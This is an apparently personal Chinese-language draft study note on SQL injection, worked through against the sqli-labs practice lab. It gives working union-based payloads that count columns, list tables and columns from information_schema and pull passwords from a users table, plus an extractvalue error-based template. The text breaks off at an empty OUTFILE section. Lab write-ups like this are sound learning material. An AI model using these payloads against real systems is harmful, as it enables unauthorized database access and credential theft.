---
title: "Re0:从零开始的web学习 1.sql注入入门"
date: "2026-12-04 08:47:00"
draft: true
tags: ["notes"]
---

*目前的笔记基于sqli-lab 1-10而写*
## 1.判断注入和闭合
进入一个数据库
#### 1. 判断闭合
最简单的就是输入单个 ' 查看页面变化
有报错就是存在注入
#### 2. 闭合格式
可能遇到多种闭合的格式
- 什么都不加，纯数字
- 什么都加，比如 ' " ) % 等等等等
## 2.开始注入！
通过报错等等尝试得到闭合方式后，就可以开始注入了
#### 1. 联合查询注入
查询结果回显时的公式化注入
以less1举例
1. 先确定列数和回显位
```
?id=1' order by 3 --+   正常
?id=1' order by 4 --+   报错，说明只有3列
```
为得到回显位，不能让原本的输出结果输出出来
输入?id=-1
使用`union`进行联合查询
```
?id=-1' union select 1,2,3 --+   页面出现 2 和 3，确定回显位
```
2. 查库查表查列查数据
根据刚才得到的列数和回显位，使用union进行联合查询
```
?id=-1' union select 1,2,database() --+    得到库名security
?id=-1' union select 1,2,group_concat(table_name) from information_schema.tables where table_schema=database() --+    得到表名email等等等等
?id=-1' union select 1,2,group_concat(column_name) from information_schema.columns where table_name='刚刚查到的表名' --+    得到列名
?id=-1' union select 1,2,password from users where id=1 --+    得到要查的东西
```
#### 2.报错注入
联合查询注入的简单升级版，适用于查询结果不回显的情况
只需将 `union <查询语句...>` 
变成 `and extractvalue(1, concat(0x7e, (<查询语句>), 0x7e))`，让回显在报错里即可

#### 3.OUTFILE

以less7举例
